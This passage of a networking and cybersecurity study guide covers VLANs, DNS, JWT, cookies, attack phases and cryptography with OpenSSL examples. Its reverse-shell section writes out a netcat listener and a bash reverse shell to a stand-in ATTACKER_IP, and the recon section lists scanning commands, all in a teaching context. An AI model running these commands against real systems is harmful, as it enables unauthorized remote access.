| Resets / carrier transitions | Flapping link, unstable cable or optic |
| Overruns / ignored | Router cannot process packets fast enough |

**Cautions**

- `clear counters` does **not** change traffic or configuration, and it usually does not reset SNMP counters, but it **destroys evidence**. Save the "before" output first.
- Do not confuse it with disruptive commands such as `clear ip route *`, `clear ip ospf process`, or `clear ip bgp *`, which reset routing.
- On Linux, use `ip -s link show eth0` and `ethtool -S eth0`. Compare two readings over time instead of clearing.

#### Other Router CLI Families

| Task | Cisco IOS | Juniper Junos | MikroTik RouterOS | VyOS / FRR on Linux |
| --- | --- | --- | --- | --- |
| Interface summary | `show ip interface brief` | `show interfaces terse` | `/ip address print` | `show interfaces` / `ip -br addr` |
| Routing table | `show ip route` | `show route` | `/ip route print` | `show ip route` |
| Enter config mode | `configure terminal` | `configure` | (always in config) | `configure` / `vtysh` |
| Save | `copy run start` | `commit` (candidate then commit) | `/export` | `commit` then `save` |

# VLAN (Virtual LAN)

A **VLAN** logically splits one physical switch (or a network of switches) into **separate Layer 2 broadcast domains**. Devices in different VLANs cannot talk directly. They need a Layer 3 device (router or Layer 3 switch). VLANs cut broadcast traffic, improve security, and group users by function rather than by physical location.

#### VLAN Ranges

| Range | Use |
| --- | --- |
| 0 and 4095 | Reserved |
| 1 | Default VLAN (all ports start here, cannot be deleted) |
| 2 to 1001 | Normal range |
| 1002 to 1005 | Reserved (FDDI and Token Ring legacy) |
| 1006 to 4094 | Extended range |

The VLAN ID is **12 bits**, so there are **4094 usable VLANs**.

#### Port Types

| Port type | Carries | Notes |
| --- | --- | --- |
| Access port | One VLAN, **untagged** | Connects end devices (PCs, printers) |
| Trunk port | Several VLANs, **tagged** with 802.1Q | Connects switches, routers, hypervisors |
| Native VLAN | Untagged traffic on a trunk (default VLAN 1) | Must match on both ends of the trunk |
| Voice VLAN | Separate VLAN for IP phones | A PC can be daisy-chained behind a phone |
| Management VLAN | VLAN with the switch's own IP | Keep it separate from user VLANs |

#### 802.1Q Tagging

```text
| Dest MAC | Src MAC | 802.1Q Tag (4 B) | EtherType | Payload | FCS |

802.1Q tag = TPID 0x8100 (16 bits) | PCP priority (3) | DEI (1) | VLAN ID (12)
```

The tag adds **4 bytes**, so a tagged Ethernet frame can be **1522 bytes** (the untagged maximum is 1518, see the Ethernet section). **QinQ (802.1ad)** stacks two tags (used by providers).

#### Basic Configuration (Cisco)

```text
Switch(config)# vlan 10
Switch(config-vlan)# name SALES

Switch(config)# interface fastEthernet 0/1
Switch(config-if)# switchport mode access
Switch(config-if)# switchport access vlan 10
Switch(config-if)# switchport voice vlan 150            ! optional IP phone VLAN

Switch(config)# interface gigabitEthernet 0/1
Switch(config-if)# switchport mode trunk
Switch(config-if)# switchport trunk native vlan 99
Switch(config-if)# switchport trunk allowed vlan 10,20,99
Switch(config-if)# switchport nonegotiate               ! turn off DTP
```

```text
Switch# show vlan brief
Switch# show interfaces trunk
Switch# show interfaces fa0/1 switchport
```

#### Inter-VLAN Routing

| Method | How it works |
| --- | --- |
| Router-on-a-stick | One trunk to a router, with one **subinterface** per VLAN |
| **SVI** on a Layer 3 switch | A virtual interface per VLAN (`interface vlan 10`), fast routing in hardware |
| Separate router interface per VLAN | Old and wasteful |

```text
! Router-on-a-stick
Router(config)# interface g0/0.10
Router(config-subif)# encapsulation dot1Q 10
Router(config-subif)# ip address 192.168.10.1 255.255.255.0

! Layer 3 switch (SVI)
Switch(config)# ip routing
Switch(config)# interface vlan 10
Switch(config-if)# ip address 192.168.10.1 255.255.255.0
Switch(config-if)# no shutdown
```

Each VLAN normally maps to **one IP subnet**, and that subnet's default gateway is the router subinterface or SVI.

#### DTP and VTP

- **DTP** (Dynamic Trunking Protocol) auto-negotiates trunks. Disable it with explicit `switchport mode access/trunk` and `switchport nonegotiate`.
- **VTP** (VLAN Trunking Protocol, Cisco) copies the VLAN database between switches (server, client, transparent, off). A switch with a **higher revision number** can overwrite every VLAN in the domain, so VTP is risky. Many networks set it to transparent or off.

#### VLAN Security (VLAN Hopping)

| Attack | How | Defense |
| --- | --- | --- |
| Switch spoofing | Attacker's port negotiates a trunk through DTP | Disable DTP, set ports to `access` |
| Double tagging | Frame with two tags exploits the **native VLAN** | Use an unused native VLAN, do not use VLAN 1 for users, never place users in the native VLAN |

Other good practices: shut down unused ports and move them to an unused "black-hole" VLAN, restrict allowed VLANs per trunk, use **Private VLANs** (isolated and community ports) where hosts must not talk to each other, and combine VLANs with ACLs and firewalls.

#### Troubleshooting

| Symptom | Check |
| --- | --- |
| Hosts in the same VLAN cannot talk | Port in the wrong VLAN, VLAN missing from the database (port shows `inactive`), trunk allowed list, STP blocking |
| VLAN works on one switch but not across switches | Trunk not up, VLAN not allowed on the trunk, **native VLAN mismatch** (CDP/STP log warnings) |
| Cannot reach other VLANs | Missing inter-VLAN routing, SVI down, wrong gateway or subnet, `ip routing` not enabled |
| Broadcast storm | Layer 2 loop, STP problem |

#### VLANs on Linux and Hypervisors

```bash
sudo ip link add link eth0 name eth0.10 type vlan id 10
sudo ip addr add 192.168.10.5/24 dev eth0.10 && sudo ip link set eth0.10 up
# netplan:  vlans: { vlan10: { id: 10, link: eth0, addresses: [192.168.10.5/24] } }
```

```powershell
Set-VMNetworkAdapterVlan -VMName "Web01" -Access -VlanId 10      # Hyper-V VM in VLAN 10
```

# Spanning Tree Protocol (STP)

Prevents Layer 2 loops in networks with redundant switch links by blocking backup paths until needed, avoiding broadcast storms. Elects a root bridge and calculates the shortest path to it from every switch.

# Additional Core Networking Concepts

#### Ports and Sockets

A port is a logical endpoint (0-65535) identifying a specific process or service on a device. A socket is the combination of an IP address and a port number, uniquely identifying a communication endpoint.

Well-known ports (0-1023): HTTP(80), HTTPS(443), FTP(21), SSH(22), DNS(53), SMTP(25).

#### MTU (Maximum Transmission Unit)

Moving Boxes Through a Doorway Analogy: Imagine you are moving into a new house and have a massive sofa. If the sofa is wider than the front door, it won't fit. You either have to take the cushions and legs off to move it in smaller pieces, or get a smaller sofa.

In Networking: Data travels across the internet in little chunks called packets. MTU is simply the strict size limit (measured in bytes) for the largest single packet allowed through a network connection. For most home networks, this limit is 1,500 bytes.

Why it matters: If a file is bigger than the MTU, your device chops it up into smaller pieces so it fits through the "doorway." If the MTU is set wrong, data gets stuck or slows down to a crawl.

The largest packet size (in bytes) that can be transmitted over a network segment without fragmentation, typically 1500 bytes for Ethernet.

#### DNS Resolution Process

1. Browser checks local cache
2. Query sent to recursive resolver (usually ISP)
3. Resolver queries root server
4. Root refers to TLD server (.com, .org)
5. TLD refers to authoritative name server
6. Authoritative server returns the IP address

#### Robots.txt

**What is robots.txt?**

`robots.txt` is a text file on a website that tells search engine crawlers which pages they should or should not access.

**Example:**

```text
User-agent: *
Disallow: /admin/
Disallow: /private/
Allow: /
Sitemap: https://example.com/sitemap.xml
```

**Key Directives:**

- `User-agent`: Specifies which crawler the rule applies to.
- `Disallow`: Tells crawlers not to access a path.
- `Allow`: Permits crawlers to access a path.
- `Sitemap`: Provides the location of the sitemap.

**Cybersecurity Note:**

- Anyone can view `robots.txt`.
- It is **not a security mechanism**.
- Malicious bots can ignore its rules.
- Protect sensitive pages using authentication and access controls.

**Useful Commands:**

```bash
curl https://example.com/robots.txt
```

##### How to Create and Manage robots.txt

**1. Create the file**

- Create a plain-text file named `robots.txt`.
- Add crawler rules, for example:

```text
User-agent: *
Disallow: /admin/
Allow: /
Sitemap: https://example.com/sitemap.xml
```

**2. Upload the file**

- Place it in the website’s root directory.
- It should be accessible at `https://example.com/robots.txt`.

**3. Manage and test it**

- Edit the file whenever crawling rules change.
- Check it in a browser or run:

```bash
curl https://example.com/robots.txt
```

- Make sure the rules are correct and don't accidentally block important pages.

**Important:** `robots.txt` does not secure private pages. Use proper authentication and access controls to protect sensitive information.

#### DHCP Process (DORA)

1. Discover - client broadcasts to find a DHCP server
2. Offer - server offers an IP address
3. Request - client requests the offered IP
4. Acknowledge - server confirms the lease

#### Proxy Server

Acts as an intermediary between client and server, used for caching, filtering content, hiding client IPs, and access control.

#### Load Balancer

Distributes incoming traffic across multiple servers to improve availability, reliability, and performance.

#### Network Topologies

Bus, Star, Ring, Mesh, Hybrid - describe the physical or logical arrangement of network devices.

#### QoS (Quality of Service)

Prioritizes certain types of traffic (e.g., VoIP, video) over others to ensure performance for critical applications.

#### Wireless Standards

- WEP - old, insecure
- WPA/WPA2 - improved security, AES encryption in WPA2
- WPA3 - current standard, stronger encryption and protection against brute-force attacks

# Cybersecurity Fundamentals

#### Core Risk Vocabulary

- **Vulnerability**: A weakness that could be exploited (e.g., unpatched software).
- **Threat**: A potential cause of an unwanted incident (e.g., an attacker, malware).
- **Risk**: The likelihood and impact of a threat exploiting a vulnerability.
- **Exploit**: The actual method/code used to take advantage of a vulnerability.

#### Principle of Least Privilege

Users and systems should be granted only the minimum access necessary to perform their function, limiting damage from compromised accounts.

#### CIA Triad

- **Confidentiality**: Ensuring only authorized users can access data (encryption, access controls).
- **Integrity**: Ensuring data isn't altered or tampered with (hashing, checksums).
- **Availability**: Ensuring systems and data are accessible when needed (redundancy, DDoS protection).

#### AAA Framework

- **Authentication**: Verifying identity (passwords, biometrics, MFA)
- **Authorization**: Granting appropriate access/permissions
- **Accounting**: Logging and tracking user activity

#### Defense in Depth

A layered security approach using multiple overlapping controls (firewalls, IDS/IPS, endpoint protection, physical security) so that if one layer fails, others still protect the system.

#### Zero Trust

A security model based on "never trust, always verify" - no user or device is trusted by default, even inside the network perimeter; continuous verification is required.

# Access Control Models

- **DAC (Discretionary Access Control)**: Resource owner decides who gets access.
- **MAC (Mandatory Access Control)**: Access governed by fixed system-wide policy/labels (e.g., government/military systems).
- **RBAC (Role-Based Access Control)**: Access granted based on job role.
- **ABAC (Attribute-Based Access Control)**: Access decisions based on attributes (user, resource, environment).

# Authentication Standards

- **MFA (Multi-Factor Authentication)**: Combines something you know (password), have (token/phone), and are (biometrics).
- **SSO (Single Sign-On)**: One login grants access to multiple systems.
- **OAuth 2.0**: Authorization framework allowing third-party apps limited access without sharing credentials.
- **SAML**: XML-based standard for exchanging authentication/authorization data, common in enterprise SSO.
- **Kerberos**: Ticket-based network authentication protocol using a trusted third party (KDC), widely used in Active Directory.

# JWT (JSON Web Token)

JSON Web Token (JWT) is a compact URL-safe means of representing claims to be transferred between two parties. A compact, self-contained token format used for authentication and information exchange, structured in three Base64URL-encoded parts separated by dots: `Header.Payload.Signature`.

#### Structure

- **Header**: Specifies the token type and signing algorithm (e.g., HS256, RS256).
- **Payload**: Contains claims (user data, expiry, issuer, etc.). Not encrypted, only encoded — never store secrets here.
- **Signature**: Verifies the token hasn't been tampered with, created by signing the header+payload with a secret (HMAC) or private key (RSA/ECDSA).

#### How It Works

1. User authenticates; server issues a signed JWT.
2. Client stores the JWT (e.g., in memory, localStorage, or a cookie) and sends it with each request (commonly `Authorization: Bearer <token>`).
3. Server verifies the signature and claims on each request — no server-side session lookup needed.

#### JWT vs Session Tokens

| JWT | Session Token |
| --- | --- |
| Stateless, self-contained | Stateful, server stores session data |
| Server doesn't need to store token | Requires session store (DB/Redis) |
| Harder to revoke before expiry | Easy to revoke (delete session) |
| Scales well across servers | Needs shared session store to scale |

#### Common Vulnerabilities

- **alg:none attack**: Attacker sets algorithm to "none" and strips the signature; poorly implemented verifiers accept it.
- **Algorithm confusion**: Tricking an RS256 verifier into treating the public key as an HMAC secret.
- **Weak secret**: Brute-forcing a short/guessable HMAC signing secret.
- **No expiry validation**: Tokens accepted indefinitely if `exp` isn't checked.
- **Sensitive data in payload**: Payload is only encoded, not encrypted — readable by anyone with the token.

# Cookies and Sessions

#### Cookies

An internet cookie (or HTTP cookie) is a small text file that a web server sends to your web browser and stores on your device. Small key-value pairs stored by the browser and sent automatically with requests to the issuing domain.

Key attributes:

- **Secure**: Only sent over HTTPS.
- **HttpOnly**: Inaccessible to JavaScript, mitigates XSS-based theft.
- **SameSite**: Controls cross-site sending (`Strict`, `Lax`, `None`) — mitigates CSRF.
- **Domain/Path**: Scopes which requests include the cookie.
- **Expires/Max-Age**: Controls cookie lifetime.

#### Sessions

A web session is a temporary connection and data-sharing period between a user's browser and a web server. Server-side state tied to a client via a session ID stored in a cookie.

```text
Login → Server creates session (stored server-side) → Session ID sent as cookie
     → Client sends cookie on each request → Server looks up session
```

#### Cookie/Session-Based Auth vs Token-Based (JWT) Auth

| Cookie/Session | JWT |
| --- | --- |
| Server stores session state | Stateless, self-contained |
| Revocation is immediate | Revocation requires extra mechanism (blocklist, short expiry) |
| Vulnerable to CSRF (mitigate with SameSite/CSRF tokens) | Not inherently CSRF-vulnerable if not stored in cookies |
| Vulnerable to session hijacking if ID leaked | Vulnerable to token theft if leaked (e.g., via XSS) |

# Reconnaissance

The information-gathering phase of an attack (or a pentest), typically split into passive and active recon.

#### Passive Recon

Gathering information without directly interacting with the target's systems.

- OSINT (WHOIS lookups, DNS records, social media, job postings, GitHub leaks)
- Search engine dorking (Google dorks)
- Certificate transparency logs (crt.sh) for subdomain discovery

#### Active Recon

Directly interacting with the target's infrastructure — noisier, more detectable.

- Port scanning (`nmap`)
- Service/version detection and OS fingerprinting
- DNS zone transfers, subdomain brute-forcing
- Banner grabbing

**Common tools:**

```bash
nmap -sV -sC -p- target.com        # full port scan with version/script detection
whois target.com
dig target.com ANY
theharvester -d target.com -b all
```

#### Enumeration

Follows recon; actively extracting detailed information from discovered services (users, shares, running software versions) to identify attack surface.

# Exploitation

The phase where an attacker leverages a discovered vulnerability to gain unauthorized access or execute code.

#### Exploit Types

- **Remote Code Execution (RCE)**: Executing arbitrary code on a target system remotely.
- **Local Privilege Escalation (LPE)**: Elevating privileges after initial access is gained.
- **Public exploits**: Pre-written exploit code (Metasploit modules, Exploit-DB) for known CVEs.
- **Custom/0-day exploits**: Exploits for vulnerabilities with no public patch or disclosure.

#### Typical Exploitation Workflow

```text
Recon → Identify vulnerable service/version
     → Find/develop exploit
     → Gain initial access (shell, RCE)
     → Post-exploitation (privilege escalation, persistence, lateral movement)
```

#### Common Frameworks/Tools

- **Metasploit**: Framework with modules for exploits, payloads, and post-exploitation.
- **Burp Suite**: Web application testing (interception, fuzzing, manual exploitation).
- **searchsploit**: CLI search against Exploit-DB.

# Reverse Shells and Bind Shells

#### Bind Shell

The target machine opens a listening port and waits for the attacker to connect. Requires the target's port to be reachable — often blocked by firewalls/NAT on the target side.

#### Reverse Shell

The target machine initiates the connection back to the attacker's listener. Preferred in practice because outbound connections are commonly less restricted than inbound ones.

```text
Attacker (listener)  ←──── connects ────  Target (victim)
```

**Attacker sets up a listener:**

```bash
nc -lvnp 4444
```

**Target connects back (example, Linux Bash):**

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

**Common reverse shell payloads:** Netcat, Bash, Python, PHP, PowerShell (Windows) — the mechanism differs, the principle is the same: victim connects out to attacker.

#### Shell Stabilization

Raw reverse shells are often unstable (no job control, no tab-completion). Common upgrade technique:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

followed by setting terminal size and enabling raw mode for a fully interactive TTY.

> **Note:** Reverse/bind shell techniques are standard penetration-testing and CTF knowledge — only use them against systems you own or are explicitly authorized to test.

# Network Security Devices

#### Firewall

Filters incoming and outgoing traffic based on defined security rules. Types include packet-filtering, stateful inspection, and next-generation firewalls (NGFW) with deep packet inspection.

#### IDS (Intrusion Detection System)

Monitors network traffic for suspicious activity and alerts administrators, but doesn't block traffic.

#### IPS (Intrusion Prevention System)

Similar to IDS but actively blocks or prevents detected threats in real time.

#### DMZ (Demilitarized Zone)

A buffer network segment placed between the internal trusted network and the untrusted internet, hosting public-facing services (web servers, mail servers) while isolating the internal network.

#### VPN (Virtual Private Network)

Creates an encrypted tunnel over a public network, allowing secure remote access. Common protocols: IPsec, OpenVPN, WireGuard, SSL/TLS VPN.

# Common Cyber Threats and Attacks

#### Malware

- **Virus**: Attaches to files, requires user action to spread.
- **Worm**: Self-replicating, spreads without user interaction.
- **Trojan**: Disguised as legitimate software.
- **Ransomware**: Encrypts data and demands payment for the decryption key.
- **Spyware**: Secretly monitors user activity.
- **Rootkit**: Hides deep in the system to maintain persistent, privileged access.

#### Phishing

Deceptive attempts (usually email) to trick users into revealing sensitive information or clicking malicious links. Variants: spear phishing (targeted), whaling (targets executives), smishing (SMS), vishing (voice).

#### Man-in-the-Middle (MITM)

An attacker secretly intercepts and potentially alters communication between two parties who believe they are communicating directly.

#### DoS / DDoS

- **DoS**: Overwhelms a system from a single source, denying service to legitimate users.
- **DDoS**: Same, but from multiple distributed sources (often a botnet), harder to mitigate.

#### SQL Injection

Attacker inserts malicious SQL code into input fields to manipulate or extract data from a database.

#### Cross-Site Scripting (XSS)

Attacker injects malicious scripts into trusted websites that execute in a victim's browser.

#### Social Engineering

Manipulating people psychologically into divulging confidential information or performing actions that compromise security.

#### Zero-Day Attack

An exploit targeting a vulnerability that is unknown to the vendor and has no available patch yet.

#### ARP Spoofing / Poisoning

Attacker sends falsified ARP messages to associate their MAC address with a legitimate IP, enabling traffic interception.

#### Brute Force Attack

Systematically attempting all possible password combinations until the correct one is found.

#### Cross-Site Request Forgery (CSRF)

Tricks an authenticated user's browser into submitting unwanted requests to a site they're logged into, performing actions without their consent.

#### Buffer Overflow

Occurs when a program writes more data to a buffer than it can hold, potentially overwriting adjacent memory and allowing arbitrary code execution.

#### Privilege Escalation

Exploiting a bug or misconfiguration to gain higher-level access than intended (vertical) or access to other accounts at the same level (horizontal).

#### Supply Chain Attack

Compromising a trusted third-party vendor or software component to indirectly attack the target organization.

#### Insider Threat

A security risk originating from someone within the organization (employee, contractor) with legitimate access.

# Cryptography

**Cryptography** is the practice of protecting information using mathematical techniques. It is used to provide **confidentiality, integrity, authentication, and non-repudiation**.

The main cryptographic concepts used in networking and Linux security are:

- Symmetric encryption
- Asymmetric encryption
- Hashing
- Digital signatures
- PKI
- Digital certificates
- SSL/TLS
- Salting

#### Symmetric Encryption

Symmetric encryption uses **the same secret key** to encrypt and decrypt data.

```text
Plaintext
   ↓
[ Encryption + Secret Key ]
   ↓
Ciphertext
   ↓
[ Decryption + Same Secret Key ]
   ↓
Plaintext
```

The main advantage is **speed**. Symmetric algorithms are much faster than asymmetric algorithms and are therefore commonly used to encrypt large amounts of data.

The main challenge is **key distribution**: both parties need to securely obtain the same secret key.

**Examples:**

| Algorithm | Description |
| --- | --- |
| AES | Modern, secure, widely used symmetric cipher |
| DES | Old 56-bit cipher; considered insecure |
| 3DES | Applies DES multiple times; legacy and deprecated |

##### AES (Advanced Encryption Standard)

AES is one of the most widely used symmetric encryption algorithms.

Common key sizes are:

- AES-128
- AES-192
- AES-256

The number represents the **key size in bits**, not the block size. AES always uses a **128-bit block size**.

AES is commonly used for:

- Disk encryption
- VPNs
- TLS
- File encryption
- Database encryption
- Application-level encryption

**Linux command:**

```bash
openssl enc -aes-256-cbc -salt -pbkdf2 -in secret.txt -out secret.txt.enc
```

This command:

- `openssl` → invokes OpenSSL.
- `enc` → uses OpenSSL's symmetric encryption interface.
- `-aes-256-cbc` → uses AES-256 in CBC mode.
- `-salt` → adds a random salt when deriving the encryption key from a password.
- `-pbkdf2` → derives the encryption key using PBKDF2.
- `-in secret.txt` → input file.
- `-out secret.txt.enc` → encrypted output file.

OpenSSL asks for a password and derives the encryption key from it.

To decrypt:

```bash
openssl enc -d -aes-256-cbc -pbkdf2 -in secret.txt.enc -out secret.txt
```

`-d` means **decrypt**.

> AES-CBC provides confidentiality but does not by itself provide authentication/integrity. Modern applications commonly prefer authenticated encryption modes such as AES-GCM.

##### DES

DES is an old symmetric encryption algorithm using an effective **56-bit key**.

Because modern computers can brute-force its key space, DES is considered **insecure** and should not be used for new systems.

```text
DES → Legacy → Insecure
AES → Modern → Preferred
```

**Linux/OpenSSL example:**

```bash
openssl enc -des-cbc -in secret.txt -out secret.des
```

This is useful mainly for understanding legacy systems, not for protecting new data.

##### 3DES (Triple DES)

3DES applies the DES operation multiple times to increase security compared with original DES.

It was historically used in:

- Banking systems
- Payment systems
- Legacy applications
- Older network protocols

However, 3DES is now considered **legacy/deprecated** and should generally be replaced with AES.

#### Asymmetric Encryption

Asymmetric cryptography uses a **pair of mathematically related keys**:

- **Public key** → can be shared with others.
- **Private key** → must remain secret.

```text
              Key Pair
             /        \\
       Public Key    Private Key
          ↓              ↓
      Share openly    Keep secret
```

Unlike symmetric encryption, the same key is not used for both operations.

Asymmetric cryptography is commonly used for:

- Secure key exchange
- Authentication
- Digital signatures
- Certificates
- SSH
- TLS

It is computationally more expensive than symmetric encryption, so systems commonly use asymmetric cryptography to establish trust or exchange keys and then use symmetric encryption for the actual data transfer.

#### RSA (Rivest-Shamir-Adleman)

RSA is a widely known asymmetric cryptographic algorithm based on the mathematical difficulty of factoring large numbers.

RSA uses:

- Public key
- Private key

It can be used for:

- Encryption
- Digital signatures
- Authentication
- Key transport

Modern RSA keys commonly use sizes such as **2048 or 3072 bits**.

**Generate an RSA private key:**

```bash
openssl genrsa -out private.key 2048
```

This creates a 2048-bit RSA private key.

**Extract the public key:**

```bash
openssl rsa -in private.key -pubout -out public.key
```

The resulting files are:

```text
private.key → Keep secret
public.key  → Can be shared
```

**Important:** RSA is generally not used to encrypt large files directly. Symmetric encryption is much more efficient for bulk data.

#### ECC (Elliptic Curve Cryptography)

ECC uses mathematical properties of **elliptic curves** to provide asymmetric cryptography.

Its major advantage is that it can provide strong security with **smaller keys** compared with RSA.

ECC is commonly used in:

- TLS
- SSH
- Digital signatures
- Mobile devices
- Modern authentication systems

Common elliptic-curve algorithms include:

- ECDSA → digital signatures
- ECDH → key agreement

**Generate an EC private key:**

```bash
openssl ecparam -name prime256v1 -genkey -noout -out ec-private.key
```

Extract the public key:

```bash
openssl ec -in ec-private.key -pubout -out ec-public.key
```

The `prime256v1` curve is also commonly referred to as **secp256r1**.

#### Diffie-Hellman (DH)

Diffie-Hellman is primarily a **key-agreement protocol**, not an encryption algorithm.

It allows two parties to establish a shared secret over an insecure network without directly transmitting the secret itself.

Simplified:

```text
Alice                          Bob
  │                             │
  │──── Public information ─────│
  │                             │
  │   Calculate shared secret   │
  │                             │
  └──────── Same secret ────────┘
```

An attacker may observe the exchanged public information but should not be able to practically calculate the resulting shared secret when appropriate parameters are used.

**Linux/OpenSSL example:**

Generate DH parameters:

```bash
openssl dhparam -out dhparam.pem 2048
```

This creates Diffie-Hellman parameters that can be used by applications supporting DH.

Modern TLS commonly uses **ephemeral Diffie-Hellman variants**, such as ECDHE, to provide forward secrecy.

#### Hashing

Hashing converts input data into a **fixed-length digest**.

```text
Input
  ↓
Hash Function
  ↓
Fixed-Length Digest
```

A cryptographic hash function should make it computationally infeasible to:

- Recover the original input from the hash.
- Find another input producing the same hash.
- Modify the input without changing the resulting digest.

Hashing is **not encryption** because there is normally no decryption operation.

Common examples:

| Algorithm | Status | Common use |
| --- | --- | --- |
| SHA-256 | Secure for general cryptographic hashing | Integrity, signatures, checksums |
| SHA-512 | Secure for general cryptographic hashing | Integrity and cryptographic applications |
| MD5 | Broken for collision resistance | Legacy checksums only |
| SHA-1 | Broken for collision resistance | Legacy systems |
| bcrypt | Password hashing | Password storage |

##### SHA-256

SHA-256 produces a **256-bit digest**, normally represented as 64 hexadecimal characters.

Example:

```bash
echo -n "hello" | sha256sum
```

The command:

- `echo -n "hello"` → outputs `hello` without a newline.
- `|` → sends the output to the next command.
- `sha256sum` → calculates the SHA-256 digest.

To hash a file:

```bash
sha256sum secret.txt
```

This is useful for checking whether a file has changed.

For example:

```text
Original file
     ↓
SHA-256
     ↓
ABC123...

File received
     ↓
SHA-256
     ↓
ABC123...
```

If both digests match, the files have the same content with extremely high probability.

##### MD5

MD5 produces a 128-bit digest but is **not considered secure for cryptographic integrity or signatures** because practical collision attacks exist.

Linux command:

```bash
md5sum secret.txt
```

MD5 may still appear in legacy systems or non-security-sensitive file identification, but it should not be selected for new security designs.

##### bcrypt

bcrypt is specifically designed for **password hashing**.

Unlike a fast hash such as SHA-256, bcrypt is intentionally computationally expensive, making large-scale password guessing more difficult.

Example:

```bash
htpasswd -bnBC 12 "" 'MyPassword' | tr -d ':\n'
```

This can generate a bcrypt password hash when the Apache `htpasswd` utility is installed.

The `12` is the bcrypt **cost factor**.

> For new password-storage systems, modern password-hashing choices may also include Argon2id, depending on application support.

#### Digital Signatures

A digital signature proves that data was signed by someone possessing a particular **private key** and that the signed data has not been altered.

Simplified process:

```text
Message
   ↓
Hash
   ↓
Sign hash with Private Key
   ↓
Digital Signature
```

The receiver uses the corresponding public key to verify the signature.

```text
Message + Signature
        ↓
 Public Key
        ↓
 Verify
        ↓
Valid / Invalid
```

Digital signatures provide:

- **Authentication** — identifies the holder of the private key.
- **Integrity** — detects changes to the signed data.
- **Non-repudiation** — provides evidence that the private-key holder created the signature, subject to the surrounding key-management and legal context.

**Linux/OpenSSL example:**

Generate a signature:

```bash
openssl dgst -sha256 -sign private.key -out signature.bin secret.txt
```

Verify it:

```bash
openssl dgst -sha256 -verify public.key -signature signature.bin secret.txt
```

If the signature matches, OpenSSL reports:

```text
Verified OK
```

If the file is modified after signing, verification fails.

#### PKI (Public Key Infrastructure)

PKI is the larger framework used to **create, distribute, manage, validate, and revoke digital certificates and public keys**.

PKI commonly involves:

- **Certificate Authority (CA)** — trusted organization that issues certificates.
- **Root CA** — trust anchor at the top of a certificate chain.
- **Intermediate CA** — issues certificates on behalf of a root CA.
- **Registration Authority (RA)** — helps validate certificate requests/identities.
- **Digital certificates** — bind identities to public keys.
- **Certificate revocation mechanisms** — such as CRLs and OCSP.

A simplified hierarchy:

```text
Root CA
   ↓
Intermediate CA
   ↓
Server Certificate
   ↓
example.com
```

When a browser connects to a secure website, it can validate the server's certificate against trusted CA certificates.

#### Digital Certificates

A digital certificate is an electronic document that binds a **public key to an identity**.

A typical TLS certificate contains information such as:

- Subject/domain information
- Public key
- Issuer
- Validity period
- Serial number
- Signature from the issuing CA
- Subject Alternative Names (SANs)

Example:

```text
example.com
     ↓
Certificate
     ↓
Public Key
     ↓
Signed by CA
```

The CA's digital signature allows clients to verify that the certificate was issued by a trusted authority.

**Inspect a certificate:**

```bash
openssl x509 -in certificate.crt -text -noout
```

This displays certificate details in human-readable form.

For a live HTTPS server:

```bash
openssl s_client -connect example.com:443 -servername example.com
```

This establishes a TLS connection and displays certificate/TLS information.

#### SSL/TLS

**TLS (Transport Layer Security)** protects data transmitted between applications over a network.

SSL is the older predecessor to TLS and is **obsolete and insecure**. Modern systems should use TLS.

TLS provides:

- Encryption
- Integrity
- Server authentication
- Optional client authentication

A simplified TLS connection:

```text
Client
  │
  │ ClientHello
  ↓
Server
  │
  │ Certificate + TLS parameters
  ↓
Client
  │
  │ Key agreement
  ↓
Secure encrypted session
```

The exact handshake differs by TLS version and negotiated cipher suite, but modern TLS generally uses asymmetric cryptography for authentication and/or key agreement and symmetric cryptography for efficient bulk encryption.

**Common port:**

```text
HTTPS → TCP 443
```

Inspect a TLS server:

```bash
openssl s_client -connect example.com:443 -servername example.com
```

Useful information can include:

- Certificate chain
- TLS version
- Negotiated cipher
- Server certificate
- Connection details

Check supported TLS versions/ciphers with tools such as:

```bash
openssl ciphers -v
```

#### Salting

A **salt** is random data added to a password before password hashing.

Without salting:

```text
Password
   ↓
Hash
   ↓
Same password → Same hash
```

With salting:

```text
Password + Random Salt
          ↓
       Hashing
          ↓
       Password Hash
```

Different users with the same password should therefore have different stored password hashes.

Example:

```text
User A:
Password + Salt A → Hash A

User B:
Password + Salt B → Hash B
```

Salting helps defend against:

- Precomputed rainbow tables
- Simple hash lookup attacks
- Identical hashes revealing identical passwords

A salt does **not** need to be secret. It is normally stored alongside the password hash.

Password-hashing algorithms such as **bcrypt, scrypt, and Argon2** automatically incorporate salts as part of their normal operation.

#### Encryption vs Hashing vs Encoding

These concepts are often confused.

| Technique | Reversible? | Uses Key? | Main Purpose |
| --- | --- | --- | --- |
| Encryption | Yes | Yes | Confidentiality |
| Hashing | No | No | Integrity / fingerprinting |
| Encoding | Yes | No | Data representation |
| Digital Signature | Verification, not decryption | Private/public key | Authenticity + integrity |

Example:

```text
Encryption:
"hello" → encrypted data → "hello"

Hashing:
"hello" → SHA-256 → digest

Encoding:
"hello" → Base64 → "aGVsbG8="
```

**Base64 is not encryption.** Anyone can decode it.

Linux example:

```bash
echo -n "hello" | base64
```

Decode:

```bash
echo -n "aGVsbG8=" | base64 -d
```

#### Symmetric vs Asymmetric

| Symmetric | Asymmetric |
| --- | --- |
| One shared secret key | Public/private key pair |
| Same secret used for encryption/decryption | Different but mathematically related keys |
| Very fast | Slower |
| Good for bulk data | Good for authentication/key exchange |
| Key distribution is challenging | Public key can be shared |
| AES | RSA, ECC |
| Used for bulk TLS encryption | Used for TLS authentication/key agreement |

#### Common Cryptography Algorithms

| Category | Examples | Main Purpose |
| --- | --- | --- |
| Symmetric encryption | AES | Encrypt bulk data |
| Legacy symmetric | DES, 3DES | Legacy systems |
| Asymmetric | RSA | Encryption/signatures |
| Asymmetric | ECC | Signatures/key agreement |
| Key agreement | DH, ECDH | Establish shared secrets |
| Hashing | SHA-256, SHA-512 | Integrity/fingerprinting |
| Legacy hashing | MD5, SHA-1 | Legacy/non-security uses |
| Password hashing | bcrypt, Argon2id | Secure password storage |
| Digital signature | RSA-PSS, ECDSA, Ed25519 | Authentication/integrity |
| Transport security | TLS | Secure network communication |

#### Where Encryption Algorithms Are Used

Real systems **combine** algorithms: an asymmetric or key-agreement algorithm to authenticate and agree on a key, a symmetric cipher for the bulk data, and a hash or MAC for integrity.

| Where | Key exchange / authentication | Bulk encryption | Integrity / hash | Notes |
| --- | --- | --- | --- | --- |
